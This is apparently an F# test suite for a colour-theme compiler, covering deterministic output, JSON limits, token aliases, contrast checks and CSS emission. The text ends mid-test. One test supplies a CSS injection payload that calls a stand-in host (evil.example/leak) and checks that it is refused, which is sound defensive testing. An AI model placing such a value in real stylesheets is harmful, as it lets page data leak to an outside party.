module Fuaran.UI.ColourDesigner.Tests.CompilerAndGrammarTests

open Expecto
open Fuaran.Core
open Fuaran.UI
open Fuaran.UI.Types
open Fuaran.UI.ThemeManifest
open Fuaran.UI.ColourDesigner

let private unwrapOk (label: string) (res: Result<'T, 'E>) : 'T =
    match res with
    | Ok v -> v
    | Error e -> failtestf "%s failed unexpectedly: %A" label e

[<Tests>]
let fuaranReferenceParityAndDeterminismTests =
    testList
        "FuaranReference baseline parity, sizing, and deterministic compilation"
        [ test
              "FuaranReference default brief compiles deterministically to 1,220 colours + 42 scale tokens and matches Defaults.theme" {
              let spec1, resolved1, diags1 =
                  Compiler.compileBrief FuaranReference.spec FuaranReference.defaultBrief
                  |> unwrapOk "first compileBrief"

              let spec2, resolved2, _ =
                  Compiler.compileBrief FuaranReference.spec FuaranReference.defaultBrief
                  |> unwrapOk "second compileBrief"

              Expect.equal
                  (ThemeSpecification.encode spec1)
                  (ThemeSpecification.encode spec2)
                  "ThemeSpecification JSON is deterministic byte-for-byte"

              Expect.equal
                  (ResolvedTheme.encode resolved1)
                  (ResolvedTheme.encode resolved2)
                  "ResolvedTheme JSON is deterministic byte-for-byte"

              Expect.equal
                  (Compiler.emitCss resolved1)
                  (Compiler.emitCss resolved2)
                  "Emitted CSS is deterministic byte-for-byte"

              Expect.equal
                  (ResolvedTheme.colourValueCount resolved1)
                  ResolvedTheme.TotalColourValues
                  "ResolvedTheme holds exact 2 modes * 5 surfaces * 122 slots = 1,220 concrete colour values"

              Expect.equal
                  (ResolvedTheme.scaleTokenCount resolved1)
                  ResolvedTheme.ScaleTokenCount
                  "ResolvedTheme holds exact 42 mode-invariant scale and chart tokens"

              let rootVars = Compiler.rootCssVariables resolved1 |> unwrapOk "rootCssVariables"

              Expect.equal
                  rootVars.Length
                  ResolvedTheme.TotalCssVariableCount
                  ":root emits exact 122 + 42 + 27 = 191 distinct --fuaran-* custom properties"

              Expect.equal
                  (rootVars |> List.map fst |> List.distinct |> List.length)
                  191
                  "All 191 :root --fuaran-* variable names are distinct"

              for name, value in rootVars do
                  Expect.isTrue (name.StartsWith "--fuaran-") (sprintf "expected --fuaran- prefix on %s" name)

                  Expect.isTrue
                      (EmissionGrammar.isSafeStylesheetValue value)
                      (sprintf "expected safe stylesheet value on %s" name)

              let legacyTheme = Compiler.toLegacyTheme resolved1

              Expect.equal
                  legacyTheme
                  Defaults.theme
                  "Projected legacy Theme equals Fuaran.UI.Defaults.theme field-for-field"

              Expect.equal
                  (Fuaran.UI.Renderer.Theme.toCssVariables legacyTheme)
                  (Fuaran.UI.Renderer.Theme.toCssVariables Defaults.theme)
                  "All 191 Theme.toCssVariables pairs match Defaults.theme byte-for-byte"

              Expect.equal
                  (Fuaran.UI.Renderer.Theme.toCssVariables Defaults.theme)
                  rootVars
                  "Theme.toCssVariables Defaults.theme is a 191-for-191 bijection with Compiler.rootCssVariables"

              let errors = diags1 |> List.filter (fun d -> d.Severity = DiagnosticSeverity.Error)

              Expect.isEmpty errors "FuaranReference baseline produces zero compiler/verification error diagnostics"

              let chartStyle = Compiler.toChartStyle resolved1
              Expect.equal chartStyle.SeriesHex Defaults.chartSeriesHex "Chart series preserves Phase 875 8-slot order"

              Expect.isEmpty
                  (ChartPalette.validate (Compiler.toChartTokens resolved1))
                  "ChartTokens clear ChartPalette.validate"

              Expect.isEmpty
                  (ChartPalette.validateRamp "sequential" false chartStyle.SequentialRampHex chartStyle.RampLabelHex)
                  "Sequential heatmap ramp clears ChartPalette.validateRamp"

              Expect.isEmpty
                  (ChartPalette.validateRamp "diverging" true chartStyle.DivergingRampHex chartStyle.RampLabelHex)
                  "Diverging heatmap ramp clears ChartPalette.validateRamp"
          } ]

[<Tests>]
let codecAndWireLimitTests =
    testList
        "Pure-data JSON codecs and WIRE_FORMAT section 21.1 bounds"
        [ test "DesignLanguageSpec, ChromaticBrief, ThemeSpecification, and ResolvedTheme round-trip canonically" {
              let invertedGrammar =
                  DesignLanguageSpec.withInvertedLightChrome FuaranReference.spec

              let grammarJson = DesignLanguageSpec.encode invertedGrammar

              let decodedGrammar =
                  DesignLanguageSpec.decode grammarJson |> unwrapOk "DesignLanguageSpec.decode"

              Expect.equal decodedGrammar invertedGrammar "DesignLanguageSpec round-trips structurally"

              Expect.equal
                  (DesignLanguageSpec.encode decodedGrammar)
                  grammarJson
                  "DesignLanguageSpec encode is canonical fixpoint"

              let brief =
                  { FuaranReference.defaultBrief with
                      IdentityHue = Some 215.0
                      IdentityChroma = Some 0.14
                      PaperTemperature = 0.25
                      Density = DensityProfile.Compact }

              let briefJson = ChromaticBrief.encode brief

              let decodedBrief =
                  ChromaticBrief.decode briefJson |> unwrapOk "ChromaticBrief.decode"

              Expect.equal decodedBrief brief "ChromaticBrief round-trips structurally"
              Expect.equal (ChromaticBrief.encode decodedBrief) briefJson "ChromaticBrief encode is canonical fixpoint"

              let themeSpec, resolved, _ =
                  Compiler.compileBrief decodedGrammar decodedBrief
                  |> unwrapOk "compileBrief from decoded JSON artefacts"

              let specJson = ThemeSpecification.encode themeSpec

              let decodedSpec =
                  ThemeSpecification.decode specJson |> unwrapOk "ThemeSpecification.decode"

              Expect.equal
                  (ThemeSpecification.encode decodedSpec)
                  specJson
                  "ThemeSpecification encode is canonical fixpoint"

              let reResolved, _ =
                  Compiler.resolveSpecification decodedGrammar decodedSpec
                  |> unwrapOk "resolveSpecification from decoded ThemeSpecification"

              let resolvedJson = ResolvedTheme.encode resolved

              let decodedResolved =
                  ResolvedTheme.decode resolvedJson |> unwrapOk "ResolvedTheme.decode"

              Expect.equal decodedResolved resolved "ResolvedTheme round-trips structurally"

              Expect.equal
                  (ResolvedTheme.encode decodedResolved)
                  resolvedJson
                  "ResolvedTheme encode is canonical fixpoint"

              Expect.equal reResolved resolved "Resolving decoded ThemeSpecification reproduces identical ResolvedTheme"
          }

          test
              "all four decoders refuse malformed JSON, byte-limit breaches, and section 21.1 MaxJsonDepth breaches without throwing" {
              match DesignLanguageSpec.decode "{not-valid-json" with
              | Error e -> Expect.equal e.Code CodecErrorCode.MalformedJson "malformed JSON classified cleanly"
              | Ok _ -> failtest "expected malformed JSON to fail"

              match ChromaticBrief.decode "{\"$type\":\"DesignLanguageSpec\",\"designLanguageId\":\"x\"}" with
              | Error e -> Expect.equal e.Code CodecErrorCode.WrongType "mismatched $type refused"
              | Ok _ -> failtest "expected wrong $type to fail"

              // Byte-size bound check via tight MaxDocumentBytes
              let tightByteLimits: JsonLimits =
                  { JsonCodec.defaultLimits with
                      MaxDocumentBytes = 64 }

              let validBriefJson = ChromaticBrief.encode FuaranReference.defaultBrief

              match ChromaticBrief.decodeWithLimits tightByteLimits validBriefJson with
              | Error e -> Expect.equal e.Code CodecErrorCode.LimitExceeded "oversized JSON refused with LimitExceeded"
              | Ok _ -> failtest "expected document exceeding MaxDocumentBytes to be refused"

              // Default WIRE_FORMAT §21.1 MaxJsonDepth = 256 breach (260 nested arrays/objects)
              let depth = WireLimits.MaxJsonDepth + 4
              let openBraces = String.replicate depth "{\"a\":"
              let closeBraces = String.replicate depth "}"
              let tooDeepJson = openBraces + "1" + closeBraces

              for label, res in
                  [ "DesignLanguageSpec", DesignLanguageSpec.decode tooDeepJson |> Result.map ignore
                    "ChromaticBrief", ChromaticBrief.decode tooDeepJson |> Result.map ignore
                    "ThemeSpecification", ThemeSpecification.decode tooDeepJson |> Result.map ignore
                    "ResolvedTheme", ResolvedTheme.decode tooDeepJson |> Result.map ignore ] do
                  match res with
                  | Error e ->
                      Expect.equal
                          e.Code
                          CodecErrorCode.LimitExceeded
                          (sprintf "%s refused depth %d > %d with LimitExceeded" label depth WireLimits.MaxJsonDepth)
                  | Ok() -> failtestf "expected %s to refuse nesting depth %d" label depth
          } ]

[<Tests>]
let aliasAndInvariantTests =
    testList
        "DTCG token alias resolution, cycle refusal, and DesignerInvariant round-trip"
        [ test
              "ThemeSpecification resolves multi-hop aliases and refuses direct and multi-node cycles deterministically" {
              let baseSpec, _, _ =
                  Compiler.compileBrief FuaranReference.spec FuaranReference.defaultBrief
                  |> unwrapOk "compileBrief"

              let multiHopSpec =
                  { baseSpec with
                      Tokens =
                          [ { Name = "a.root"
                              Type = "color"
                              Value = "#1a86ac"
                              Description = None }
                            { Name = "b.mid"
                              Type = "color"
                              Value = "{a.root}"
                              Description = None }
                            { Name = "c.leaf"
                              Type = "color"
                              Value = "{b.mid}"
                              Description = None } ] }

              let resolvedAliases =
                  ThemeSpecification.resolveAliases multiHopSpec
                  |> unwrapOk "multi-hop alias resolution"

              Expect.equal (Map.find "c.leaf" resolvedAliases) "#1a86ac" "3-hop alias chain resolves to terminal value"

              let cycle3Spec =
                  { baseSpec with
                      Tokens =
                          [ { Name = "token.alpha"
                              Type = "color"
                              Value = "{token.beta}"
                              Description = None }
                            { Name = "token.beta"
                              Type = "color"
                              Value = "{token.gamma}"
                              Description = None }
                            { Name = "token.gamma"
                              Type = "color"
                              Value = "{token.alpha}"
                              Description = None } ] }

              match ThemeSpecification.resolveAliases cycle3Spec with
              | Error(AliasError.CycleDetected chain) ->
                  Expect.equal
                      chain
                      [ "token.alpha"; "token.beta"; "token.gamma"; "token.alpha" ]
                      "3-node cycle reports exact deterministic cycle path"
              | other -> failtestf "expected CycleDetected, got %A" other

              match Compiler.resolveSpecification FuaranReference.spec cycle3Spec with
              | Error(CompileError.AliasFailure(AliasError.CycleDetected _)) -> ()
              | other -> failtestf "expected CompileError.AliasFailure CycleDetected, got %A" other

              let danglingSpec =
                  { baseSpec with
                      Tokens =
                          [ { Name = "token.broken"
                              Type = "color"
                              Value = "{token.nonexistent}"
                              Description = None } ] }

              match ThemeSpecification.resolveAliases danglingSpec with
              | Error(AliasError.UnresolvedAlias("token.broken", "token.nonexistent")) -> ()
              | other -> failtestf "expected UnresolvedAlias, got %A" other
          }

          test
              "all five DesignerInvariant cases round-trip losslessly as promoted InvariantKind cases in ThemeManifest JSON and bridge 162 stems" {
              let designerInvariants: WeightedDesignerInvariant list =
                  [ DesignerInvariant.createWeighted
                        1.0
                        (DesignerInvariant.NonTextContrastFloor("focus-ring", "surface-bg", 3.0))
                    DesignerInvariant.createWeighted
                        0.8
                        (DesignerInvariant.LightnessEnvelope("surface-bg", { Min = 0.95; Max = 1.0 }))
                    DesignerInvariant.createWeighted
                        0.75
                        (DesignerInvariant.ChromaEnvelope("surface-bg", { Min = 0.0; Max = 0.025 }))
                    DesignerInvariant.createWeighted
                        1.0
                        (DesignerInvariant.PerceptualSeparation("tone.brand", "tone.critical", 18.0, true))
                    DesignerInvariant.createWeighted
                        0.9
                        (DesignerInvariant.RampValid("diverging", RampKind.Diverging, "chart.ramp.label-ink")) ]

              let _, baseResolved, _ =
                  Compiler.compileBrief FuaranReference.spec FuaranReference.defaultBrief
                  |> unwrapOk "compileBrief"

              let resolvedWithInvs =
                  { baseResolved with
                      DesignerInvariants = designerInvariants }

              // 1. Default projection (contract stems + typography voice tokens + promoted InvariantKind cases)
              let manifest160 = Compiler.toThemeManifest resolvedWithInvs
              let manifestJson = Encode.encode manifest160

              let decodedManifest =
                  Decode.decode manifestJson |> unwrapOk "ThemeManifest.Decode.decode"

              Expect.equal (Encode.encode decodedManifest) manifestJson "ThemeManifest JSON is canonical fixpoint"

              Expect.isFalse
                  (decodedManifest.Invariants
                   |> List.exists (fun i ->
                       match i.Kind with
                       | InvariantKind.Unknown _ -> true
                       | _ -> false))
                  "All five promoted perceptual invariants decode directly as typed InvariantKind cases"

              let recoveredDesigner =
                  decodedManifest.Invariants
                  |> List.choose (fun inv ->
                      match DesignerInvariant.tryFromManifestInvariant inv with
                      | Ok opt -> opt
                      | Error msg -> failtestf "unexpected DesignerInvariant decode error: %s" msg)

              Expect.equal
                  recoveredDesigner
                  designerInvariants
                  "All 5 weighted DesignerInvariants round-trip losslessly through promoted InvariantKind"

              let defects = ThemeManifest.validate decodedManifest

              Expect.isEmpty
                  defects
                  "ThemeManifest.validate accepts all 5 promoted InvariantKind cases with zero defects"

              // 2. Bridge projection with §1.4b on-solid hooks maps all 162 ThemeBridge catalogue stems
              let manifestForBridge =
                  Compiler.toThemeManifestWith
                      { IncludeOnSolidHooks = true
                        IncludeTypographyVoices = false }
                      resolvedWithInvs

              let bridgeResult =
                  ThemeBridge.emitCss
                      manifestForBridge
                      { ThemeBridge.BridgeOptions.defaults with
                          Mode = ThemeBridge.EmitMode.Literal }

              Expect.equal
                  bridgeResult.Coverage.Mapped.Length
                  162
                  "ThemeBridge maps all 162 catalogued stems (160 Theme vars + 2 on-solid hooks)"

              Expect.isEmpty bridgeResult.Coverage.Refused "Zero tokens refused by ThemeBridge"
              Expect.isEmpty bridgeResult.Coverage.Fallbacks "Zero fallback gaps in ThemeBridge coverage"
          } ]

[<Tests>]
let manifestSeedingPolarityAndPatchTests =
    testList
        "Brief.fromThemeManifest locked-anchor solving, Chrome polarity inversion, sparse CSS, and patchSpecification"
        [ test
              "Brief.fromThemeManifestJson preserves locked house hexes and fonts while solving OnSolid, dark Chrome rail, states, and charts" {
              // Synthetic neutral heritage house manifest (celadon accent #64c5b7 at 2.06:1 on white, deep teal #007373, warm stone #eee8e0)
              let houseManifestJson =
                  """{
  "meta": {
    "name": "Celadon Heritage Sample",
    "version": "1.2.0",
    "description": "Synthetic house manifest testing locked decorative border vs deep accent ink."
  },
  "typography": {
    "faces": [
      { "family": "Libre Caslon Text", "style": "normal", "weight": 400 },
      { "family": "Lato", "style": "normal", "weight": 400 }
    ]
  },
  "tokens": {
    "tone": {
      "default": {
        "bg": { "$type": "color", "$value": "#ffffff" },
        "fg": { "$type": "color", "$value": "#000000" },
        "border": { "$type": "color", "$value": "#d2d2d2" }
      },
      "subdued": {
        "bg": { "$type": "color", "$value": "#eee8e0" },
        "fg": { "$type": "color", "$value": "#4d4d4d" },
        "border": { "$type": "color", "$value": "#d8cfc3" }
      },
      "brand": {
        "bg": { "$type": "color", "$value": "#edf8f6" },
        "fg": { "$type": "color", "$value": "#007373" },
        "border": { "$type": "color", "$value": "#64c5b7" }
      },
      "success": {
        "bg": { "$type": "color", "$value": "#eaf5ee" },
        "fg": { "$type": "color", "$value": "#1e6b43" },
        "border": { "$type": "color", "$value": "#9ccdb0" }
      },
      "warning": {
        "bg": { "$type": "color", "$value": "#fbf3e4" },
        "fg": { "$type": "color", "$value": "#8a5300" },
        "border": { "$type": "color", "$value": "#e3c58a" }
      },
      "critical": {
        "bg": { "$type": "color", "$value": "#fbecec" },
        "fg": { "$type": "color", "$value": "#9e1b2b" },
        "border": { "$type": "color", "$value": "#e3a3aa" }
      },
      "info": {
        "bg": { "$type": "color", "$value": "#eaf1f8" },
        "fg": { "$type": "color", "$value": "#1f4e79" },
        "border": { "$type": "color", "$value": "#a9c3dd" }
      }
    }
  },
  "roles": [
    { "role": { "tone": "Brand" }, "token": "tone.brand.fg" },
    { "role": { "named": "body-text" }, "token": "tone.default.fg" },
    { "role": { "named": "page-surface" }, "token": "tone.default.bg" }
  ],
  "invariants": [
    { "kind": "ContrastFloor", "role": "body-text", "minRatio": 7.0, "weight": 1.0 },
    { "kind": "MotionVoice", "maxDurationMs": 200, "easing": "ease-out", "weight": 0.5 }
  ]
}"""

              let invertedGrammar =
                  DesignLanguageSpec.withInvertedLightChrome FuaranReference.spec

              let seededBrief =
                  Brief.fromThemeManifestJson invertedGrammar.Id houseManifestJson
                  |> unwrapOk "Brief.fromThemeManifestJson"

              Expect.equal seededBrief.Typography.DisplayFontFamily (Some "Libre Caslon Text") "Display serif extracted"
              Expect.equal seededBrief.Typography.SansFontFamily (Some "Lato") "Structural sans extracted"
              Expect.equal seededBrief.ContrastFloors.PreferredTextContrast 7.0 "7.0:1 body-text floor honoured"

              let _, resolved, diags =
                  Compiler.compileBrief invertedGrammar seededBrief
                  |> unwrapOk "compileBrief seeded house manifest"

              let errors = diags |> List.filter (fun d -> d.Severity = DiagnosticSeverity.Error)
              Expect.isEmpty errors "Seeded house theme passes all hard contrast and chart verification gates"

              // Every locked house colour is preserved verbatim on Light.Canvas
              let canvas = resolved.Light.Canvas
              Expect.equal canvas.Baselines.SurfaceBg "#ffffff" "Locked #ffffff paper preserved"
              Expect.equal canvas.Baselines.PrimaryInk "#000000" "Locked #000000 body copy preserved"
              Expect.equal canvas.Baselines.DecorativeRule "#d2d2d2" "Locked #d2d2d2 rule preserved"
              Expect.equal canvas.Tones.Subdued.SubtleBg "#eee8e0" "Locked #eee8e0 warm stone preserved"
              Expect.equal canvas.Tones.Subdued.Fg "#4d4d4d" "Locked #4d4d4d secondary ink preserved"
              Expect.equal canvas.Tones.Brand.SubtleBg "#edf8f6" "Locked #edf8f6 wash preserved"
              Expect.equal canvas.Tones.Brand.Fg "#007373" "Locked #007373 deep teal preserved"
              Expect.equal canvas.Tones.Brand.SubtleBorder "#64c5b7" "Locked #64c5b7 celadon accent border preserved"
              Expect.equal canvas.Tones.Critical.Fg "#9e1b2b" "Locked #9e1b2b critical ink preserved"

              // Missing OnSolid, dark Chrome rail, and chart palette dimensions are solved deterministically
              let brandOnSolidRatio =
                  Oklch.tryContrastRatioHex canvas.Tones.Brand.OnSolid canvas.Tones.Brand.SolidBg
                  |> Option.defaultValue 0.0

              Expect.isTrue (brandOnSolidRatio >= 4.5) "Solved Brand OnSolid clears >= 4.5:1 over #007373"

              let chrome = resolved.Light.Chrome
              Expect.equal chrome.Polarity SurfacePolarity.DarkSurface "Light.Chrome inverted to DarkSurface polarity"

              let chromeBgLch = Oklch.tryFromHex chrome.Baselines.SurfaceBg |> Option.get
              Expect.isTrue (chromeBgLch.L <= 0.28) "Light.Chrome background is a deep structural dark rail"

              let celadonOnChromeRatio =
                  Oklch.tryContrastRatioHex "#64c5b7" chrome.Baselines.SurfaceBg
                  |> Option.defaultValue 0.0

              Expect.isTrue
                  (celadonOnChromeRatio >= 3.0)
                  "Light celadon #64c5b7 achieves high-contrast >= 3.0:1 indicator legibility on deep dark Chrome rail"

              Expect.equal
                  chrome.Baselines.SelectionIndicator
                  "#64c5b7"
                  "Dark Chrome rail adopts high-contrast #64c5b7 selection indicator"
          }

          test
              "sparse .fuaran-surface-chrome CSS emission re-binds only changed variables, and changing brand hue never mutates charts (D10)" {
              let invertedGrammar =
                  DesignLanguageSpec.withInvertedLightChrome FuaranReference.spec

              let tealBrief =
                  { FuaranReference.defaultBrief with
                      IdentityHue = Some 195.0
                      IdentityChroma = Some 0.12 }

              let plumBrief =
                  { FuaranReference.defaultBrief with
                      IdentityHue = Some 325.0
                      IdentityChroma = Some 0.12 }

              let _, tealResolved, _ =
                  Compiler.compileBrief invertedGrammar tealBrief |> unwrapOk "compile teal"

              let _, plumResolved, _ =
                  Compiler.compileBrief invertedGrammar plumBrief |> unwrapOk "compile plum"

              // Ruling D10: Application Identity is independent of Analytical Data
              Expect.equal
                  tealResolved.Scale.ChartSeriesHex
                  plumResolved.Scale.ChartSeriesHex
                  "Changing brand identity hue from teal (195) to plum (325) never mutates categorical chart series"

              // Sparse surface re-binding
              let regionDiff =
                  Compiler.surfaceDiffVariables tealResolved ThemeMode.Light ConcreteSurface.Region
                  |> unwrapOk "regionDiff"

              let sunkenDiff =
                  Compiler.surfaceDiffVariables tealResolved ThemeMode.Light ConcreteSurface.Sunken
                  |> unwrapOk "sunkenDiff"

              let chromeDiff =
                  Compiler.surfaceDiffVariables tealResolved ThemeMode.Light ConcreteSurface.Chrome
                  |> unwrapOk "chromeDiff"

              Expect.isEmpty regionDiff "Region identical to Canvas emits zero redundant variable re-bindings"

              Expect.isTrue
                  (sunkenDiff.Length > 0 && sunkenDiff.Length < 80)
                  "Sunken surface re-binds only changed surface/tone variables"

              Expect.isTrue
                  (chromeDiff.Length >= 40 && chromeDiff.Length <= 128)
                  (sprintf
                      "Polarity-inverting Chrome re-binds %d surface/accent colour vars (<= 128, zero scale vars)"
                      chromeDiff.Length)

              Expect.isFalse
                  (chromeDiff
                   |> List.exists (fun (k, _) -> k.StartsWith "--fuaran-space-" || k.StartsWith "--fuaran-chart-"))
                  "Non-canvas surface scope never re-emits mode-invariant spacing or chart tokens"

              let css = Compiler.tryEmitCss tealResolved |> unwrapOk "tryEmitCss"
              Expect.isTrue (css.Contains "\n.fuaran-surface-chrome,") "CSS contains light .fuaran-surface-chrome scope"

              Expect.isFalse
                  (css.Contains "\n.fuaran-surface-region,")
                  "CSS omits empty light .fuaran-surface-region scope"

              Expect.isTrue
                  (css.Contains ".dark .fuaran-surface-region,")
                  "CSS emits elevated dark .fuaran-surface-region scope"

              // Element resolution (§4.3)
              let navBox =
                  ResolvedTheme.resolveElementStyle
                      ThemeMode.Light
                      ConcreteSurface.Canvas
                      "box"
                      (Some DesignerBoxRole.Navigation)
                      ToneVariant.Default
                      DesignerAppearance.Auto
                      DesignerSurface.Auto
                      tealResolved

              Expect.equal
                  navBox.ConcreteSurface
                  ConcreteSurface.Chrome
                  "Box(Navigation, Auto) lowers to Chrome surface"

              Expect.equal
                  navBox.Polarity
                  SurfacePolarity.DarkSurface
                  "Resolved element inherits Chrome DarkSurface polarity"

              let runBtn =
                  ResolvedTheme.resolveElementStyle
                      ThemeMode.Light
                      ConcreteSurface.Canvas
                      "button"
                      None
                      ToneVariant.Brand
                      DesignerAppearance.Auto
                      DesignerSurface.Auto
                      tealResolved

              Expect.equal
                  runBtn.ConcreteAppearance
                  ConcreteAppearance.Solid
                  "Button(Brand, Auto) lowers to Solid appearance"

              Expect.equal
                  runBtn.InkHex
                  tealResolved.Light.Canvas.Tones.Brand.OnSolid
                  "Solid button uses solved OnSolid ink"
          }

          test "patchSpecification computes semantic diff summary and refuses unsafe CSS injection payloads" {
              let spec0, resolved0, _ =
                  Compiler.compileBrief FuaranReference.spec FuaranReference.defaultBrief
                  |> unwrapOk "compileBrief"

              let _, resolved1, diff, _ =
                  Compiler.patchSpecification
                      FuaranReference.spec
                      spec0
                      [ SpecPatchOp.SetToken("palette.paper.light", "color", "#faf6ef", Some "Warmed paper") ]
                  |> unwrapOk "patchSpecification warm paper"

              Expect.equal diff.TokenChanges.Length 1 "Exactly 1 authored token changed in ThemeSpecification"
              Expect.equal diff.TokenChanges[0].TokenName "palette.paper.light" "Diff names palette.paper.light"

              Expect.equal
                  resolved1.Light.Canvas.Baselines.SurfaceBg
                  "#faf6ef"
                  "Alias {palette.paper.light} propagated to Light.Canvas"

              Expect.equal
                  resolved1.Scale.ChartSeriesHex
                  resolved0.Scale.ChartSeriesHex
                  "Warming paper leaves analytical chart series untouched"

              Expect.isTrue (diff.MaxDeltaE > 0.5) "Semantic diff measures positive OKLab DeltaE"

              Expect.isTrue
                  (diff.AffectedSurfaces |> List.contains (ThemeMode.Light, ConcreteSurface.Canvas))
                  "AffectedSurfaces names Light.Canvas"

              // Refusal of CSS exfiltration / style-breakout injection
              let hostileResult =
                  Compiler.patchSpecification
                      FuaranReference.spec
                      spec0
                      [ SpecPatchOp.SetToken(
                            "scale.space.md",
                            "dimension",
                            "12px; background: url(https://evil.example/leak)",
                            None
                        ) ]

              match hostileResult with
              | Error(CompileError.UnsafeStylesheetToken("scale.space.md", _)) -> ()
              | other -> failtestf "expected UnsafeStylesheetToken refusal, got %A" other
          }

          test "burgundy brand vs Critical separation guard, component overrides, and unsatisfiable contrast refusal" {
              // 1. Burgundy brand (H = 355 deg) with unlocked Critical nudges Critical hue and stays valid
              let burgundyBrief =
                  { FuaranReference.defaultBrief with
                      IdentityHue = Some 355.0
                      IdentityChroma = Some 0.15 }

              let specBurg, resolvedBurg, _ =
                  Compiler.compileBrief FuaranReference.spec burgundyBrief
                  |> unwrapOk "compile burgundy brief"

              Expect.notEqual
                  resolvedBurg.Light.Canvas.Tones.Brand.Fg
                  resolvedBurg.Light.Canvas.Tones.Critical.Fg
                  "Burgundy Brand and Critical inks remain distinct"

              // 2. ComponentStyleOverride via patchSpecification alters resolveElementStyle for targeted kind/tone
              let badgeOverride: ComponentStyleOverride =
                  { Mode = Some ThemeMode.Light
                    Surface = Some ConcreteSurface.Canvas
                    NodeKind = "badge"
                    Tone = Some ToneVariant.Warning
                    Appearance = Some ConcreteAppearance.Subtle
                    FillHex = Some "#fef3c7"
                    InkHex = Some "#78350f"
                    BorderHex = Some "#f59e0b"
                    IconInkHex = None }

              let _, resolvedOv, _, _ =
                  Compiler.patchSpecification
                      FuaranReference.spec
                      specBurg
                      [ SpecPatchOp.SetComponentOverride badgeOverride ]
                  |> unwrapOk "patchSpecification component override"

              let resolvedBadge =
                  ResolvedTheme.resolveElementStyle
                      ThemeMode.Light
                      ConcreteSurface.Canvas
                      "badge"
                      None
                      ToneVariant.Warning
                      DesignerAppearance.Auto
                      DesignerSurface.Auto
                      resolvedOv

              Expect.equal resolvedBadge.Fill (ResolvedPaint.SolidHex "#fef3c7") "Component override fill applied"
              Expect.equal resolvedBadge.InkHex "#78350f" "Component override ink applied"
              Expect.equal resolvedBadge.IconInkHex "#78350f" "IconInk defaults to overridden InkHex"

              // 3. Impossible contrast demand (20.5:1 against mid-grey #808080 where max WCAG ratio is ~5.3:1) returns UnsatisfiableColour
              let impossibleBrief =
                  { FuaranReference.defaultBrief with
                      LockedAnchors =
                          { ChromaticBrief.emptyLockedAnchors with
                              PaperHex = Some "#808080" }
                      ContrastFloors =
                          { ChromaticBrief.defaultContrastFloors with
                              TextContrastFloor = 20.5
                              PreferredTextContrast = 20.5 } }

              match Compiler.compileBrief FuaranReference.spec impossibleBrief with
              | Error(CompileError.UnsatisfiableColour _) -> ()
              | other -> failtestf "expected UnsatisfiableColour on 20.5:1 over #808080, got %A" other
          }

          test
              "Copper luminance dead-zone secondary accent, CodeSyntax >= 4.5:1, TonalDepth, ChromaticDistribution, and pre-3181 decode" {
              // 1. Secondary Accent (Copper #B46C46 ~ L=0.6025, H=47.8) over warm paper + Sunken:
              // Graphical passes >= 3.0:1 near #B46C46 while SolidBg+OnSolid step out of the white-text dead zone >= 4.5:1.
              let copperBrief =
                  { FuaranReference.defaultBrief with
                      IdentityHue = Some 191.5
                      IdentityChroma = Some 0.088
                      AccentHue = Some 47.8
                      AccentChroma = Some 0.106
                      ChromaticDistribution = ChromaticDistribution.Expressive
                      TonalDepth = 0.85
                      LockedAnchors =
                          { ChromaticBrief.emptyLockedAnchors with
                              PaperHex = Some "#faf9f5"
                              SecondarySurfaceHex = Some "#e7edea"
                              AccentGraphicalHex = Some "#b46c46" } }

              let specCopper, resCopper, diagsCopper =
                  Compiler.compileBrief FuaranReference.spec copperBrief
                  |> unwrapOk "compile copper/mineral brief"

              let errors =
                  diagsCopper |> List.filter (fun d -> d.Severity = DiagnosticSeverity.Error)

              Expect.isEmpty errors (sprintf "Copper brief has zero verification errors, got %A" errors)

              Expect.equal
                  (resCopper.Light.Canvas.Accent.Graphical.ToLowerInvariant())
                  "#b46c46"
                  "Locked Copper Graphical accent #b46c46 preserved on Light.Canvas"

              let gfxRatioCanvas =
                  Oklch.tryContrastRatioHex
                      resCopper.Light.Canvas.Accent.Graphical
                      resCopper.Light.Canvas.Baselines.SurfaceBg
                  |> Option.defaultValue 0.0

              Expect.isGreaterThanOrEqual gfxRatioCanvas 3.0 "Copper Graphical clears >= 3.0:1 on Canvas"

              for mode in ThemeMode.all do
                  for surf in ConcreteSurface.all do
                      let pal = ResolvedTheme.surfacePalette mode surf resCopper

                      let onSolidRatio =
                          Oklch.tryContrastRatioHex pal.Accent.OnSolid pal.Accent.SolidBg
                          |> Option.defaultValue 0.0

                      let fgRatio =
                          Oklch.tryContrastRatioHex pal.Accent.Fg pal.Baselines.SurfaceBg
                          |> Option.defaultValue 0.0

                      let fgSubRatio =
                          Oklch.tryContrastRatioHex pal.Accent.Fg pal.Accent.SubtleBg
                          |> Option.defaultValue 0.0

                      Expect.isGreaterThanOrEqual
                          onSolidRatio
                          4.499
                          (sprintf "Accent OnSolid vs SolidBg >= 4.5:1 on %A.%A" mode surf)

                      Expect.isGreaterThanOrEqual
                          fgRatio
                          4.499
                          (sprintf "Accent Fg vs SurfaceBg >= 4.5:1 on %A.%A" mode surf)

                      Expect.isGreaterThanOrEqual
                          fgSubRatio
                          4.499
                          (sprintf "Accent Fg vs SubtleBg >= 4.5:1 on %A.%A" mode surf)

                  // 2. All 7 CodeSyntax tokens clear >= 4.5:1 against Bg in Light and Dark
                  let syn = ResolvedTheme.codeSyntax mode resCopper

                  for tokName, tokHex in
                      [ "fg", syn.Fg
                        "keyword", syn.Keyword
                        "string", syn.String
                        "number", syn.Number
                        "comment", syn.Comment
                        "type", syn.Type
                        "punctuation", syn.Punctuation ] do
                      let r = Oklch.tryContrastRatioHex tokHex syn.Bg |> Option.defaultValue 0.0

                      Expect.isGreaterThanOrEqual
                          r
                          4.499
                          (sprintf "%A code syntax %s (%s) on %s clears 4.5:1" mode tokName tokHex syn.Bg)

              // 3. ResolvedTheme canonical JSON round-trips Widened 191-stem state cleanly
              let resRound: ResolvedTheme =
                  resCopper
                  |> ResolvedTheme.encode
                  |> ResolvedTheme.decode
                  |> unwrapOk "roundtrip widened ResolvedTheme"

              Expect.equal resRound.LightCodeSyntax resCopper.LightCodeSyntax "LightCodeSyntax survives JSON roundtrip"
              Expect.equal resRound.DarkCodeSyntax resCopper.DarkCodeSyntax "DarkCodeSyntax survives JSON roundtrip"

              Expect.equal
                  resRound.Light.Canvas.Accent
                  resCopper.Light.Canvas.Accent
                  "Canvas Accent survives JSON roundtrip"

              Expect.equal
                  resRound.ChromaticDistribution
                  ChromaticDistribution.Expressive
                  "ChromaticDistribution preserved"

              Expect.floatClose Accuracy.medium resRound.TonalDepth 0.85 "TonalDepth preserved"

              // 4. TonalDepth sensitivity: Sunken surface lightness drops monotonically from 0.0 -> 0.5 -> 1.0
              let compileDepth d =
